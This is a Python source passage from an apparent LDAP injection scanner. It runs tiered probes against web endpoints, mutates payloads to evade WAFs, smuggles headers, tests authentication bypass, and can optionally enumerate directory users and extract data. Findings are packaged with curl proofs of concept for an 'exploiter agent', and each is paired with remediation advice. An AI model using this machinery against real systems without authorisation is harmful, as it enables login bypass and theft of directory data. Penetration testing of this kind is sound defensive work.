                    continue

                validated = self._handle_signal(
                    ep=ep, param=param, payload=pl, baseline=baseline,
                    result=result, resp=resp,
                    is_header=False, server_type=server_type,
                    framework=framework)

                if not validated:
                    continue

                mutation_validated += len(validated)
                found.extend(validated)
                info(f"    Mutation success! {pl.technique} bypass found and validated")

                if any(f.verification_grade == VerificationGrade.CONFIRMED.value for f in validated):
                    break
                if mutation_validated >= 2:
                    break

        # V12: DynamicPayloadRefiner — escalate if only partial signals seen
        if not found and t0_signals_fired and self._dpr:
            # Build a synthetic partial result from T0 to seed the refiner
            partial = DetectionResult(
                fired=True, score=2.0, signals=[],
                severity=Severity.LOW, evidence="t0_partial")
            dpr_pl, dpr_result = self._dpr.refine(ep, param, baseline, partial)
            if dpr_pl and dpr_result:
                dpr_found = self._handle_signal(
                    ep=ep, param=param, payload=dpr_pl,
                    baseline=baseline, result=dpr_result,
                    resp=None, server_type=server_type, framework=framework)
                if dpr_found:
                    found.extend(dpr_found)
                    info(f"    [DPR] Escalation success: {dpr_pl.technique}")

        return found, inconclusives

    def _run_tier2_boolean(
        self, ep: Endpoint, param: str,
        baseline: Baseline
    ) -> Optional[HandoffFinding]:
        """
        Run Tier 2 paired boolean probes with Median-of-3 statistical confirmation (v3.0).
        Returns HandoffFinding only if TRUE/FALSE differential is stable and confirmed.
        """
        t2_payloads = PayloadEngine.build_tier2(
            context  = ep.context_type,
            survived = self._client._survived_chars,
        )
        true_pl  = next((p for p in t2_payloads if p.technique == "bool_true"), None)
        false_pl = next((p for p in t2_payloads if p.technique == "bool_false"), None)
        
        if not true_pl or not false_pl:
            return None

        true_bodies:  List[str] = []
        false_bodies: List[str] = []

        # Median-of-3 sampling for stability
        for pl_template, collection in [(true_pl, true_bodies), (false_pl, false_bodies)]:
            for _ in range(3):
                if not self._budget.acquire_injection(): break
                data = build_injection_data(ep, param, pl_template.raw, self._cfg.deterministic_suffix)
                resp = self._client.send_endpoint(ep, data, phase="injection")
                if resp: collection.append(resp.text or "")

        if len(true_bodies) < 2 or len(false_bodies) < 2:
            return None

        # 1. Compute intra-group variance (stability check)
        t_intra = [sim_delta(true_bodies[i], true_bodies[j]) for i in range(len(true_bodies)) for j in range(i+1, len(true_bodies))]
        f_intra = [sim_delta(false_bodies[i], false_bodies[j]) for i in range(len(false_bodies)) for j in range(i+1, len(false_bodies))]
        
        max_intra_noise = max(statistics.median(t_intra) if t_intra else 0.0, 
                              statistics.median(f_intra) if f_intra else 0.0)

        # 2. Compute inter-group differential
        inter_samples = [sim_delta(t, f) for t in true_bodies for f in false_bodies]
        med_inter_delta = statistics.median(inter_samples)

        # 3. Oracle Firing Condition
        # Inter-group delta must exceed intra-group noise by a safety margin
        if med_inter_delta < (max_intra_noise + 0.02) or med_inter_delta < baseline.bool_threshold:
            return None

        # Proceed with confirmation using representatives
        true_body  = true_bodies[0]
        false_body = false_bodies[0]
        d5 = self._pipeline._d5_boolean(true_body, false_body, baseline)
        if not d5:
            return None

        detect_msg(f"  T2 Median-of-3 Oracle confirmed (delta={med_inter_delta:.3f}, noise={max_intra_noise:.3f}): "
                   f"{ep.url}:{param}")
        
        result = DetectionResult(
            fired=True, score=d5.score,
            signals=[d5], severity=Severity.MEDIUM,
            evidence=d5.evidence,
        )
        
        # Verify with universal probe
        v_result = self._verifier.verify(ep, param, "*(|(uid=a*))", baseline)

        return self._build_handoff_finding(
            ep=ep, param=param, pl=true_pl,
            result=result, grade=v_result["grade"],
            v_result=v_result,
            server_type="generic", framework="generic",
            inj_body=true_body,
        )

    def _run_tier6_second_order(
        self, ep: Endpoint, param: str,
        baseline: Baseline
    ) -> List[HandoffFinding]:
        """
        Marker injection for second-order reflections (OE2 fix).
        Injects, waits for configurable delay, then probes for reflection.
        """
        uid = uuid.uuid4().hex[:6]
        payloads = PayloadEngine.build_tier6_second_order(uid)
        found: List[HandoffFinding] = []
        
        for pl in payloads:
            if not self._budget.acquire_injection(): break
            
            # Step 1: Trigger Injection
            data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
            self._client.send_endpoint(ep, data, phase="injection")
            
            # Step 2: Wait for background processing (configurable, default 1s not 3s)
            time.sleep(self._cfg.second_order_delay)
            
            # Step 3: Follow-up Probe
            # We re-fetch the baseline (wildcard) to see if marker is now in the filter
            resp = self._client.send_endpoint(ep, build_injection_data(ep, param, "*", self._cfg.deterministic_suffix), phase="injection")
            if resp is None: continue
            
            # Step 4: Detection
            body = resp.text or ""
            marker = f"HELLHOUND_{uid}"
            if marker in body:
                refl_in_filter = LDAP_FILTER_REFLECT_RE.search(body)
                if refl_in_filter or LDAP_ERRORS_RE.search(body):
                    detect_msg(f"  T6 Second-order reflection confirmed: {ep.url}:{param}")
                    result = DetectionResult(
                        fired=True, score=3.0,
                        signals=[DetectionSignal("SecondOrder", 3.0, "Marker reflected in unsafe context", marker)],
                        severity=Severity.HIGH,
                        evidence=f"Marker {marker} detected in second-order reflection",  # FIXED: Added missing evidence
                    )
                    v_res = self._verifier.verify(ep, param, "*", baseline)
                    found.append(self._build_handoff_finding(
                        ep, param, pl, result, v_res["grade"], v_res, "generic", "generic", body
                    ))
                    break # One success per param is enough
        return found

    def _build_handoff_finding(
        self, ep: Endpoint, param: str,
        pl: Payload, result: DetectionResult,
        grade: VerificationGrade,
        v_result: Dict[str, Any],
        server_type: str, framework: str,
        inj_body: str = "",
    ) -> HandoffFinding:
        sev, sev_reason = severity_from_score(
            result.score,
            result.has_auth_bypass,
            result.has_error,
        )
        if grade == VerificationGrade.CONFIRMED:
            if sev.value < Severity.MEDIUM.value:
                sev = Severity.MEDIUM
                sev_reason += " (grade-lifted)"

        # ── [E9] V15: Method-based confidence override ───────────────────────
        # Use the higher of score-based confidence and method-based confidence.
        v_method = v_result.get("method", "unknown")
        method_conf = METHOD_CONFIDENCE.get(v_method, 50)
        base_conf   = v_result.get("confidence", 0)
        final_conf  = max(base_conf, method_conf) if grade != VerificationGrade.REJECTED else 0

        # ── Fix: correct diff_ratio ──────────────────────────────────────────
        bl            = self._baselines.get(ep.key)
        diff_ratio    = sim_delta(bl.body, inj_body) if (bl and inj_body) else 0.0
        bl_resp_class = (bl.response_class if bl else ResponseClass.STATIC.value)

        # Extract LDAP markers
        error_snippet: Optional[str] = None
        filter_refl:   Optional[str] = None
        t_zscore:      Optional[float] = None
        t_delta:       Optional[float] = None

        for sig in result.signals:
            if sig.detector == "LDAPError":
                error_snippet = sig.evidence[:100]
            elif sig.detector == "FilterReflection":
                filter_refl = sig.evidence[:100]
            elif sig.detector == "TimingOracle":
                m = re.search(r"z=([\d.]+)", sig.evidence)
                if m: t_zscore = float(m.group(1))
                m2 = re.search(r"t=([\d.]+)", sig.evidence)
                if m2: t_delta = float(m2.group(1)) * 1000

        # Map severity to CVSS (v3.0)
        cvss_vec, cvss_score = assign_cvss(
            sev.name, pl.technique, 
            ep.auth_state == AuthState.AUTH, 
            result.has_auth_bypass
        )

        # Build context
        raw_req = build_raw_request(ep, param, pl.raw)
        expl_ctx = {
            "session_context": {"cookies": self._cfg.cookies, "headers": self._cfg.extra_headers},
            "csrf_tokens": self._client.csrf_manager.get_tokens(),
            "raw_request_hash": hashlib.sha256(raw_req.encode()).hexdigest(),
            "reproducer_steps": [
                f"1. Navigate to {ep.url}",
                f"2. Inject payload {pl.raw!r} into parameter {param}",
                f"3. Observe {result.indicator if hasattr(result, 'indicator') else result.evidence}"
            ],
            "alternative_payloads": [], # populated by caller
        }

        return HandoffFinding(
            finding_id              = finding_id(),
            scan_id                 = self._cfg.scan_id,
            timestamp               = now_iso(),
            endpoint_url            = ep.url,
            http_method             = ep.method.upper(),
            parameter_name          = param,
            auth_state              = ep.auth_state.value,
            payload_raw             = pl.raw,
            payload_encoding        = "raw",
            payload_technique       = pl.technique,
            payload_tier            = pl.tier.name,
            verification_grade      = grade.value,
            verification_steps      = v_result.get("proof", []),
            reproduction_confidence = final_conf,   # [E9] method-based confidence
            severity                = sev.name,
            severity_reason         = sev_reason,
            baseline_response_class = bl_resp_class,
            injected_response_class = result.response_class,
            detection_signals       = [s.detector for s in result.signals],
            diff_ratio              = round(diff_ratio, 4),
            timing_zscore           = t_zscore,
            timing_delta_ms         = t_delta,
            ldap_error_snippet      = error_snippet,
            filter_reflection       = filter_refl,
            oob_triggered           = (pl.tier == PayloadTier.TIER4_OOB and result.fired),
            curl_poc                = build_curl_poc(
                ep, param, pl.raw,
                cookies=self._client.session_cookies,
                extra_headers=self._cfg.extra_headers or None,
            ),
            raw_http_request        = raw_req,
            ldap_server_type        = server_type,
            framework_detected      = framework,
            waf_detected            = self._client.waf_detected,
            survived_metacharacters = sorted(self._client._survived_chars),
            cvss_vector             = cvss_vec,
            cvss_score              = cvss_score,
            remediation_guidance    = get_remediation(framework),
            exploiter_context       = expl_ctx,
            non_destructive_confirmed = result.non_destructive_confirmed,
            second_order            = result.second_order,
            affected_ldap_attributes = [],
            schema_enumerated       = False,
            # [E9] Detection method used for this finding
            impact_scenario         = f"Detection method: {v_method} | Confidence: {final_conf}%",
        )

    def scan_endpoint(
        self, ep: Endpoint,
        server_type: str = "generic",
        framework:   str = "generic",
    ) -> Tuple[List[HandoffFinding], List[InconclusiveFinding]]:
        """
        Full injection scan for one endpoint.
        Returns Tuple of (findings, inconclusives).
        """
        baseline = self._get_baseline(ep)
        if baseline is None:
            verbose(f"  No baseline for {ep.key} — skipping")
            return ([], [])  # FIXED: Return tuple instead of empty list

        # Wave 3: Tier 0 gate across ALL params (§4.2)
        # We sweep every param with a Tier 0 probe first.
        # This prevents missing signals in multi-param endpoints while saving budget.
        all_found: List[HandoffFinding] = []
        qualified_params: List[Tuple[str, Optional[DetectionResult]]] = []  # FIXED: Allow Optional[DetectionResult]

        if not self._cfg.force_scan:
            for param in ep.params[:12]:
                hit, res = self._run_tier0_for_param(ep, param, baseline)
                if hit and res:
                    qualified_params.append((param, res))
            
            # [E3] V15: If T0 missed but endpoint is auth, promote all params anyway.
            # Auth endpoints are highest priority targets — never gate them out.
            if not qualified_params:
                if ep.is_auth_ep:
                    verbose(f"  [V15-E3] T0 gate missed but auth endpoint — promoting all params")
                    qualified_params = [(p, None) for p in ep.params[:12]]
                else:
                    verbose(f"  T0 gate: no signal across {len(ep.params)} params at {ep.url} — skipping")
                    return ([], [])
        else:
            # Force scan: all params qualify
            qualified_params = [(p, None) for p in ep.params[:12]]

        # Wave 4: Header Injection Loop (§7.6, 9)
        # We only run this if endpoint is already qualified or force_scan is on
        header_qualified: List[Tuple[str, DetectionResult]] = []
        if qualified_params or self._cfg.force_scan:
            for hname in LDAP_HEADERS:
                hit, res = self._run_tier0_for_header(ep, hname, baseline)
                if hit and res:
                    header_qualified.append((hname, res))
        
        all_inconclusives: List[InconclusiveFinding] = []

        # V15 [E3]: Lowered ldap_prob floor from 15 → 5 so broad class of endpoints
        # (non-auth, unknown prob) still enter the injection pipeline.
        # Auth endpoints always scan regardless of ldap_prob.
        ldap_port_confirmed = bool(getattr(self._cfg, '_ldap_ports_confirmed', []))
        if ep.ldap_prob < 5 and not ep.is_auth_ep and not ldap_port_confirmed:
            return [], []

        # V14: Credential Stuffing Oracle — confirm LDAP backend on auth endpoints
        if ep.is_auth_ep and len(ep.params) >= 2:
            user_p = next((p for p in ep.params if any(
                t in p.lower() for t in ["user","login","email","uid","account"])), ep.params[0])
            pass_p = next((p for p in ep.params if any(
                t in p.lower() for t in ["pass","pwd","password","secret"])), ep.params[-1])
            if user_p != pass_p:
                cso_result = self._cso.probe(ep, user_p, pass_p)
                if cso_result["ldap_backend_confirmed"]:
                    ep.ldap_prob = min(ep.ldap_prob + 25, 95)
                    self._memory.record_success(ep.url)

        # 1. Full Tier 1 injection for qualified params
        for param, t0_res in qualified_params:
            boundary = self._pbs.solve(ep, param, baseline)
            t1_found, t1_inc = self._run_tier1_param(
                ep=ep, param=param, baseline=baseline,
                server_type=server_type, framework=framework,
                t0_signals_fired=(t0_res is not None),
                boundary=boundary)
            all_found.extend(t1_found)
            all_inconclusives.extend(t1_inc)

            # V11 — Cross-parameter validation on CONFIRMED findings
            confirmed_here = [f for f in t1_found
                              if f.verification_grade == VerificationGrade.CONFIRMED.value]
            if confirmed_here and len(ep.params) > 1:
                for cf in confirmed_here:
                    cpv = self._cross_param_val.validate(
                        ep=ep, trigger_param=param,
                        trigger_payload=cf.payload_raw,
                        baseline=baseline, pipeline=self._pipeline,
                        budget=self._budget)
                    if cpv["cross_param_confirmed"]:
                        cf.reproduction_confidence = min(
                            100, cf.reproduction_confidence + cpv["confidence_boost"])
                        cf.verification_steps.append(
                            f"cross_param: {len(cpv['sibling_anomalies'])} sibling anomalies confirmed")
                        vprint(f"  [CrossParam] Confirmed via {len(cpv['sibling_anomalies'])} siblings on {ep.url}")

            # V13 — State Validator: confirm auth bypass on CONFIRMED auth-ep findings
            for cf in confirmed_here:
                if ep.is_auth_ep or "bypass" in cf.payload_technique.lower():
                    sv_result = self._sv.validate(
                        ep=ep, param=param,
                        payload=cf.payload_raw,
                        baseline_body=baseline.body or "",
                        cfg=self._cfg)
                    if sv_result.confirmed_bypass:
                        cf.verification_steps.append(
                            f"state_validator: AUTH_BYPASS_CONFIRMED "
                            f"cookies={sv_result.new_cookies} "
                            f"identity={sv_result.identity}")
                        cf.reproduction_confidence = min(
                            cf.reproduction_confidence + 15, 100)
                        cf.exploiter_context["is_auth_bypass"] = True
                        info(f"  [StateValidator] Auth bypass confirmed: {sv_result.narrative}")

            # V13+V14 — DataExtractionProbe on CONFIRMED findings (gated behind --extract)
            if confirmed_here and self._dep_engine and self._cfg.extract:
                dep_result = self._dep_engine.probe(ep, param, baseline)
                if dep_result["extraction_confidence"] > 0:
                    for cf in confirmed_here:
                        cf.verification_steps.append(
                            f"data_extraction: conf={dep_result['extraction_confidence']}% "
                            f"attr_triggered={[x['filter'] for x in dep_result['attr_triggered']]} "
                            f"enum_chars={dep_result['enum_chars']}")
                        cf.exploiter_context = cf.exploiter_context or {}
                        cf.exploiter_context["data_extraction"] = dep_result
                    info(f"  [DataExtraction] {dep_result['extraction_confidence']}% "
                         f"confidence, {len(dep_result['enum_chars'])} enumerable chars")

            # V11 — Early exit: once a param is CONFIRMED injectable, skip remaining params
            if (confirmed_here and not self._cfg.force_scan
                    and self._cfg.threads <= 4):
                vprint(f"  [EarlyExit] CONFIRMED on {ep.url}:{param} — skipping {len(qualified_params)-1} remaining params")
                break

            # Tier 2 boolean oracle — only if T1 found no CONFIRMED
            if not any(f.verification_grade == VerificationGrade.CONFIRMED.value for f in t1_found):
                t2_finding = self._run_tier2_boolean(ep, param, baseline)
                if t2_finding:
                    all_found.append(t2_finding)

            # Tier 6 second-order — only on write-like non-auth endpoints
            if not ep.is_auth_ep and ep.method.upper() in ("POST", "PUT", "PATCH"):
                t6_found = self._run_tier6_second_order(ep, param, baseline)
                all_found.extend(t6_found)

            # V6: EMA-guided polymorphic WAF bypass sweep (uses PolymorphicBypassGenerator EMA)
            if self._client.waf_detected and self._cfg.polymorphic_waf:
                last_t1 = PayloadEngine.build_tier1(
                    server_type=server_type, framework=framework,
                    context=ep.context_type,
                    survived=self._client._survived_chars,
                    failed=self._memory.failed_payloads,
                )[:1]
                for base_pl in last_t1:
                    # Use PolymorphicBypassGenerator for EMA-learned depth-chained mutations
                    poly_gen_ema = getattr(self, "_poly_gen_ema", None)
                    if poly_gen_ema is None:
                        break
                    poly_payloads = poly_gen_ema.generate(base_pl, depth=self._cfg.poly_depth, max_variants=6)
                    for pl in poly_payloads:
                        if not self._budget.acquire_for_phase("injection"):
                            break
                        data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
                        resp = self._client.send_endpoint(ep, data, phase="injection")
                        if resp is None:
                            continue
                        result = self._pipeline.run(resp, baseline, pl)
                        if result.fired:
                            poly_gen_ema.mark_success(pl.technique.replace("poly_", ""))
                            all_found.extend(self._handle_signal(
                                ep=ep, param=param, payload=pl, baseline=baseline,
                                result=result, resp=resp,
                                server_type=server_type, framework=framework))
                        else:
                            poly_gen_ema.mark_failure(pl.technique.replace("poly_", ""))

            # V8: ChainedPayloadMutator sweep — deep mutation chains from CP memory
            if (self._chained_mutator is not None
                    and self._client.waf_detected
                    and self._cfg.polymorphic_waf):
                t1_seed = PayloadEngine.build_tier1(
                    server_type=server_type, framework=framework,
                    context=ep.context_type,
                    survived=self._client._survived_chars,
                    failed=self._memory.failed_payloads,
                )[:1]
                for base_pl in t1_seed:
                    mutated_pls = self._chained_mutator.mutate(
                        base_pl,
                        waf_name  = self._client.waf_name,
                        framework = framework,
                    )
                    for pl in mutated_pls:
                        if not self._budget.acquire_for_phase("injection"):
                            break
                        data = build_injection_data(ep, param, pl.raw,
                                                    self._cfg.deterministic_suffix)
                        resp = self._client.send_endpoint(ep, data, phase="injection")
                        if resp is None:
                            continue
                        result = self._pipeline.run(resp, baseline, pl)
                        if result.fired:
                            if self._cp_memory:
                                chain_tag = pl.desc.split("[chain:")[-1].rstrip("]") \
                                            if "[chain:" in pl.desc else "unknown"
                                self._cp_memory.record_encoding(chain_tag, success=True)
                                self._cp_memory.record_payload(pl.raw, success=True)
                            all_found.extend(self._handle_signal(
                                ep=ep, param=param, payload=pl, baseline=baseline,
                                result=result, resp=resp,
                                server_type=server_type, framework=framework))
                        else:
                            if self._cp_memory:
                                self._cp_memory.record_payload(pl.raw, success=False,
                                                               waf_blocked=True)

        # 2. Full Tier 1 injection for qualified headers + header-smuggle variants
        for hname, t0_res in header_qualified:
            t1_found, t1_inc = self._run_tier1_header(
                ep=ep, hname=hname, baseline=baseline,
                server_type=server_type, framework=framework)
            all_found.extend(t1_found)
            all_inconclusives.extend(t1_inc)

            # V6: Header smuggle polymorphic variants
            poly_gen_ema = getattr(self, "_poly_gen_ema", None)
            if poly_gen_ema and self._cfg.polymorphic_waf:
                for base_pl in PayloadEngine.build_tier1(
                    server_type=server_type, framework=framework,
                    context="header", survived=self._client._survived_chars,
                )[:2]:
                    for smug_hdr, smug_pl in poly_gen_ema.generate_header_smuggle(base_pl):
                        if not self._budget.acquire_for_phase("injection"):
                            break
                        resp = self._client.send_header(ep, smug_hdr, smug_pl.raw)
                        if resp is None:
                            continue
                        result = self._pipeline.run(resp, baseline, smug_pl)
                        if result.fired:
                            all_found.extend(self._handle_signal(
                                ep=ep, param=smug_hdr, payload=smug_pl,
                                baseline=baseline, result=result, resp=resp,
                                is_header=True, server_type=server_type,
                                framework=framework))

        # V6: Post-confirm LDAP enumeration (gated on --enumerate / enumerate_schema)
        if self._enum_engine and self._cfg.enumerate_schema:
            confirmed_findings = [
                f for f in all_found
                if f.verification_grade == VerificationGrade.CONFIRMED.value
            ]
            for cf in confirmed_findings[:1]:  # Run on first confirmed per endpoint
                enum_result = self._enum_engine.enumerate(
                    ep, cf.parameter_name, baseline, server_type)
                cf.exploiter_context["enumeration"] = enum_result
                cf.schema_enumerated = bool(
                    any(v for v in enum_result.get("users", {}).values()) or
                    any(v for v in enum_result.get("groups", {}).values()))

        return all_found, all_inconclusives

    def _run_tier0_for_param(
        self, ep: Endpoint, param: str, baseline: Baseline
    ) -> Tuple[bool, Optional[DetectionResult]]:
        """
        Run Tier 0 probes for a specific parameter.
        V7 FIX: Stricter gate — require score >= 3.0 OR 2+ signals to qualify.
        Single weak signal (e.g., minor length diff) no longer escalates to Tier 1.
        This prevents budget waste on dynamic apps with natural response variation.
        """
        t0_results: List[DetectionResult] = []
        for pl in PayloadEngine.build_tier0():
            if self._memory.should_skip(pl.raw):
                continue
            if not self._budget.acquire_for_phase("tier0"):
                break

            data = build_injection_data(ep, param, pl.raw, self._cfg.deterministic_suffix)
            resp = self._client.send_endpoint(ep, data, phase="tier0")
            if resp is None:
                continue
            result = self._pipeline.run(resp, baseline, pl)
            if result.fired:
                t0_results.append(result)

        if not t0_results:
            return False, None

        # V7: Multi-probe aggregation — require strong signal
        best = max(t0_results, key=lambda r: r.score)
        n_fired = len(t0_results)

        # Gate: score >= 3.0 (high-confidence single signal) OR 2+ probes fired
        if best.score >= 3.0 or n_fired >= 2:
            probe(f"  T0 qualified: {ep.url}:{param} score={best.score:.1f} probes_fired={n_fired}")
            return True, best

        verbose(f"  T0 skipped: {ep.url}:{param} score={best.score:.1f} < 3.0, n={n_fired} < 2")
        return False, None

    def _run_tier0_for_header(
        self, ep: Endpoint, hname: str, baseline: Baseline
    ) -> Tuple[bool, Optional[DetectionResult]]:
        """Wave 4: Run Tier 0 probes for a specific header (§7.6)."""
        for pl in PayloadEngine.build_tier0():
            if not self._budget.acquire_for_phase("tier0"):
                return False, None
                                
            resp = self._client.send_header(ep, hname, pl.raw, phase="tier0")
            if resp is None:
                continue
            result = self._pipeline.run(resp, baseline, pl)
            if result.fired:
                probe(f"  T0 Header signal: {ep.url}:{hname} score={result.score:.1f}")
                return True, result
        return False, None

    def _run_tier1_header(
        self, ep: Endpoint, hname: str, baseline: Baseline,
        server_type: str, framework: str
    ) -> Tuple[List[HandoffFinding], List[InconclusiveFinding]]:
        """Wave 4: Run Tier 1 injection for a header (§7.6)."""
        all_found = []
        inconclusives = []
        payloads = PayloadEngine.build_tier1(
            server_type = server_type,
            framework   = framework,
            context     = "header",
            survived    = self._client._survived_chars,
            failed      = self._memory.failed_payloads,
            limit       = self._cfg.max_payloads_tier1, # ← C3.3
        )
        for pl in payloads:
            if not self._budget.acquire_for_phase("injection"):
                break
            
            resp = self._client.send_header(ep, hname, pl.raw)
            if resp is None: continue
            
            result = self._pipeline.run(resp, baseline, pl)
            if result.fired:
                found = self._handle_signal(
                    ep=ep, param=hname, payload=pl,
                    baseline=baseline, result=result,
                    resp=resp, is_header=True)
                all_found.extend(found)
        return all_found, inconclusives

    @property
    def fp_filtered_count(self) -> int:
        return self._fp_count

    @property
    def signals_fired_count(self) -> int:
        return self._sig_count

# ═══════════════════════════════════════════════════════════════════════════════
# §19  PHASE 7 — DEDUPLICATION + JSON HANDOFF + AUDIT LOG
# ═══════════════════════════════════════════════════════════════════════════════

class FindingDeduplicator:
    """
    Cross-thread deduplication.
    V7 FIX: Key is now (url + param + structural_payload_hash) not technique.
    This prevents the same vulnerability from being reported twice just because
    two different technique names (auth_bypass vs or_chain) found it.
    The structural hash normalizes whitespace/case so near-identical payloads group correctly.
    Best-graded variant wins; alternatives stored for exploiter agent.
    """

    _GRADE_ORDER = {
        VerificationGrade.CONFIRMED.value:  4,
        VerificationGrade.PROBABLE.value:   3,
        VerificationGrade.CANDIDATE.value:  2,
        VerificationGrade.REJECTED.value:   1,
    }

    _TECHNIQUE_FAMILIES = {
        "bool_true":   "boolean",
        "bool_false":  "boolean",
        "bool_enum":   "boolean",
        "or_chain":    "bypass",
        "auth_bypass": "bypass",
        "ad_bypass":   "bypass",
        "ol_bypass":   "bypass",
        "null_byte":   "bypass",
        "url_encoded": "bypass",
        "structural":  "probe",
        "syntax":      "probe",
        "wildcard":    "probe",
        "waf_url":     "waf_bypass",
        "waf_hex":     "waf_bypass",
        "oob_referral":"oob",
    }

    @classmethod
    def _family(cls, technique: str) -> str:
        return cls._TECHNIQUE_FAMILIES.get(
            technique, technique.split("_")[0])

    @classmethod
    def _payload_structural_hash(cls, payload_raw: str) -> str:
        """
        V7: Normalize payload to a structural hash for grouping.
        Strips whitespace, lowercases, removes LDAP metachar separators,
        then hashes to 10 chars. Near-identical payloads that only differ
        in case or spacing produce the same hash and are grouped.
        """
        normalized = re.sub(r'[\s]+', '', payload_raw.lower())
        # Keep only structural markers, remove specific values
        structural = re.sub(r'(?<=[=(])[a-z0-9@._\-]{4,}(?=[)&|*])', 'V', normalized)
        return hashlib.md5(structural.encode()).hexdigest()[:10]

    @classmethod
    def _key(cls, f: HandoffFinding) -> str:
        """
        V7 FIX: Key = (method, netloc, path, param, structural_payload_hash)
        Previously used technique family which caused same vuln to report twice
        when two technique names (auth_bypass, or_chain) produced similar payloads.
        """
        p = urlparse(f.endpoint_url)
        payload_hash = cls._payload_structural_hash(f.payload_raw or "")
        return (f"{f.http_method}:"
                f"{p.netloc.lower()}"
                f"{(p.path.rstrip('/') or '/').lower()}"
                f":{f.parameter_name}:{payload_hash}")

    @classmethod
    def dedup(cls,
              findings: List[HandoffFinding]
              ) -> List[HandoffFinding]:
        """Deduplicate and merge findings."""
        groups: Dict[str, List[HandoffFinding]] = {}
        for f in findings:
            k = cls._key(f)
            groups.setdefault(k, []).append(f)

        result: List[HandoffFinding] = []
        for key, group in groups.items():
            # Pick best graded — highest confidence wins ties
            best = max(
                group,
                key=lambda x: (
                    cls._GRADE_ORDER.get(
                        x.verification_grade, 0),
                    x.reproduction_confidence,
                )
            )
            # Collect alternative payloads
            alts = [
                f.payload_raw for f in group
                if f.payload_raw != best.payload_raw
            ][:5]
            best.alternative_payloads = alts

            # Dual-state: if both auth and unauth found
            states = {f.auth_state for f in group}
            if len(states) > 1:
                best.auth_state = AuthState.BOTH.value

            result.append(best)

        # Sort by severity then confidence
        _SEV_ORD = {
            "CRITICAL": 4, "HIGH": 3,
            "MEDIUM": 2, "LOW": 1, "INFO": 0
        }
        result.sort(key=lambda x: (
            -_SEV_ORD.get(x.severity, 0),
            -x.reproduction_confidence,
        ))
        return result


def _remediation_for_finding(f: "HandoffFinding") -> str:
    """V14: Framework-specific remediation templates."""
    fw  = (f.framework_detected or "generic").lower()
    sev = (f.severity or "medium").lower()
    base = "Sanitize all LDAP filter inputs before passing to directory queries. "
    if "spring" in fw:
        base += ("Spring LDAP: use LdapTemplate with Spring's LdapEncoder.filterEncode() "
                 "on all user-supplied filter components.")
    elif "django" in fw:
        base += ("Django: use python-ldap3's escape_filter_chars() or the ldap3 library's "
                 "Connection.search() with escape_filter_chars applied to all inputs.")
    elif "node" in fw or "express" in fw:
        base += ("Node.js: use the ldapjs library's ldap.parseFilter() + attribute "
                 "sanitization, or the ldap-escape npm package on all filter values.")
    elif "php" in fw:
        base += ("PHP: use ldap_escape() (PHP 5.6+) with LDAP_ESCAPE_FILTER on all "
                 "user-controlled values before constructing LDAP filters.")
    elif "ad" in (f.ldap_server_type or "").lower():
        base += ("Active Directory: enforce LdapConnectionOptions.ReferralChasing=ReferralChasingOption.None, "
                 "use DirectorySearcher with strongly-typed filter construction.")
    else:
        base += "Use parameterized directory queries or an LDAP abstraction layer with input escaping."
    if sev in ("critical", "high"):
        base += " Deploy WAF rule to block LDAP metacharacters: *, (, ), backslash, NUL, |, &."
    return base



# [removed 383 lines -- class HandoffSerializer superseded by core/reporter.py (write_report/to_json)]


# [removed 216 lines -- class ScanSessionLogger superseded by core/agent.py (ScanHandoff.phase_timings/coverage_notes)]


# ═══════════════════════════════════════════════════════════════════════════════
# §V8-A  CONTROL PLANE INTELLIGENCE — Adaptive Scan Brain
# ═══════════════════════════════════════════════════════════════════════════════

class ControlPlaneMemory:
    """
    Persistent scan-scoped memory. Tracks what worked, what failed,
    per endpoint and globally. Feeds all phases for adaptive behavior.
    """
    def __init__(self):
        self._lock               = threading.Lock()
        # payload_raw → (success_count, fail_count, waf_blocked)
        self._payload_outcomes:  Dict[str, List[int]] = defaultdict(lambda: [0, 0, 0])
        # encoding_name → success_count
        self._encoding_scores:   Dict[str, int]       = defaultdict(int)
        # endpoint_url → {"rate_limited": bool, "instability": float}
        self._endpoint_states:   Dict[str, Dict]      = defaultdict(dict)
        # Which params produced signals per endpoint
        self._param_signals:     Dict[str, Set[str]]  = defaultdict(set)
        # Stack + WAF context
        self.framework:          str                  = "generic"
        self.waf_name:           Optional[str]        = None
        self.stack_hints:        Dict[str, Any]       = {}
        # Session tokens (CSRF / auth)
        self._csrf_map:          Dict[str, str]       = {}
        self._auth_tokens:       Dict[str, str]       = {}
        # Global scan health
        self.total_rate_limits:  int                  = 0
        self.consecutive_blocks: int                  = 0
        self.adaptive_delay:     float                = 0.0
        # Cross-endpoint storage markers (for second-order)
        self._stored_markers:    List[Dict]           = []

    # ── Payload feedback ──────────────────────────────────────────────────────

    def record_payload(self, raw: str, success: bool, waf_blocked: bool = False) -> None:
        with self._lock:
            o = self._payload_outcomes[raw[:60]]
            if success:          o[0] += 1
            elif waf_blocked:    o[2] += 1
            else:                o[1] += 1

    def top_encodings(self, n: int = 3) -> List[str]:
        with self._lock:
            ranked = sorted(self._encoding_scores.items(),
                            key=lambda x: x[1], reverse=True)
            return [k for k, _ in ranked[:n]]

    def record_encoding(self, name: str, success: bool) -> None:
        with self._lock:
            self._encoding_scores[name] += (2 if success else -1)

    def best_payloads(self, n: int = 5) -> List[str]:
        with self._lock:
            scored = {
                k: v[0] - v[1] * 0.5
                for k, v in self._payload_outcomes.items()
            }
            return [k for k, _ in sorted(scored.items(),
                    key=lambda x: x[1], reverse=True)[:n]]

    # ── Rate limit & throttle ─────────────────────────────────────────────────

    def record_rate_limit(self, url: str) -> float:
        """Record a rate-limit hit; return recommended delay."""
        with self._lock:
            self._endpoint_states[url]["rate_limited"] = True
            self.total_rate_limits  += 1
            self.consecutive_blocks += 1
            # Exponential back-off capped at 15s
            self.adaptive_delay = min(
                0.5 * (2 ** min(self.consecutive_blocks, 5)), 15.0)
            return self.adaptive_delay

    def record_success(self, url: str) -> None:
        with self._lock:
            self.consecutive_blocks = max(0, self.consecutive_blocks - 1)
            self.adaptive_delay     = max(0.0, self.adaptive_delay * 0.8)

    def is_rate_limited(self, url: str) -> bool:
        with self._lock:
            return self._endpoint_states.get(url, {}).get("rate_limited", False)

    # ── CSRF / Session ────────────────────────────────────────────────────────

    def update_csrf(self, url: str, token: str) -> None:
        with self._lock:
            self._csrf_map[url] = token

    def get_csrf(self, url: str) -> Optional[str]:
        with self._lock:
            return self._csrf_map.get(url)

    # ── Cross-endpoint marker tracking ───────────────────────────────────────

